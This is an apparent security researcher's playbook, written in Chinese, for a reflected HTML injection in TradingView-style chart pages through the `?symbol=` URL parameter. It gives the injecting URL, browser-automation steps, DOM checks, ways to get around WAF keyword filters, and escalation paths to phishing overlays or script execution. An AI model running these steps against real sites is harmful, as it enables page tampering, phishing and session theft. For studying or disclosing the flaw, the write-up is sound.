# /chart/?symbol= → 品种搜索弹窗 defaultValue → token sink dangerouslySetInnerHTML

## 适用面
SPA 图表站（TradingView 及其白标）的图表页从 URL query `?symbol=` 取「当前品种」，工具栏「品种搜索」弹窗用它做 defaultValue 预填；搜索无命中时，footer 的 token 渲染分支把用户输入的原始 token 拼进 `dangerouslySetInnerHTML` 的 `<span class="token">`。

与「链上代币元数据 → 搜索下拉 description」那条存储型注入的区别：本条不需要任何可写数据源，URL 参数本身就是注入源，单链接自给自足。

## 前置
- 匿名即可（无需登录、无需会话）
- 必须真实浏览器：sink 在点击后才由客户端渲染
- 前端 WAF 常按关键词拦（本例 CloudFront：`onerror`/`<svg`/`<iframe`/`<script` 一律 403）→ 先用无害标签 `<img id=x >`

## 步骤

### 1) URL 注入到当前品种
```bash
curl -sS -D - --noproxy '*' -o /dev/null \
 'https://<HOST>/chart/?symbol=AAPL%3Cimg%20id%3Dx6467%20%3E'
# 200（SPA 壳）；真正判据在浏览器
```
浏览器打开同一 URL，判：
- `document.title === 'AAPL<IMG ID=X6467 >'`
- `#header-toolbar-symbol-search.innerText === 'AAPL<IMG ID=X6467 >'`

说明 query 未做 HTML 过滤，且已进入「当前品种」状态。

### 2) 打开搜索弹窗（唯一交互，不要键盘输入）
```python
page.click('#header-toolbar-symbol-search')
# 判据：input[placeholder] 的 value === 'AAPL<IMG ID=X6467 >'
# 前端自动发 GET https://<symbol-search-host>/symbol_search/v3/?text=AAPL%3CIMG+ID%3DX6467+%3E&...&search_type=undefined
```
弹窗 defaultValue 由 URL 驱动 —— 这是把「只能手打」变成「一条链接」的关键。

### 3) 制造「当前页签 0 命中、其它市场有结果」
```python
page.click('#symbol-search-tabs >> text=Forex')
# 判据：并发 search_type=forex → symbols=0；search_type=undefined → symbols>0
# 组件进入 ResetTabFilter（footer 出现 "not found in <tab> / There are also N symbols in other markets"）
```

### 4) DOM 断言（HTML 注入成立）
```js
document.querySelectorAll('[data-name="symbol-search-dialog"] [class*="token"]')[0].innerHTML
// "AAPL<img id=\"X6467\">"
document.querySelectorAll('#X6467').length  // 1
```
生成**真实元素**才算成立；只看到 JSON 里的尖括号不算。

## 失败时的常见原因
- curl 抓页面 HTML 找不到注入点：SPA 客户端渲染，sink 只在点击 + 0 命中后才生成
- 没切到 0 命中页签 → footer token 分支不渲染
- payload 含 `onerror` / `svg` / `iframe` / `script` → 边缘 WAF 403（响应体是 CDN 错误页，不是应用页）
- 浏览器没等 chunk 加载完就断言
- 目标 CSP 若含 `'unsafe-inline'` 或放行外部脚本域，可继续升级为脚本执行；本例 `script-src` 为白名单+nonce，故仅到 HTML 注入

## 影响
一条链接 + 受害者点一次搜索按钮 = 目标源上的任意 HTML 注入（同源钓鱼表单覆盖、页面破坏、DOM clobbering）。若站内有可脚本化的 sink 或 CSP 宽松，可直接升级为源内 JS 执行/会话劫持；匿名态无会话 cookie 可窃时不要硬写「会话劫持」。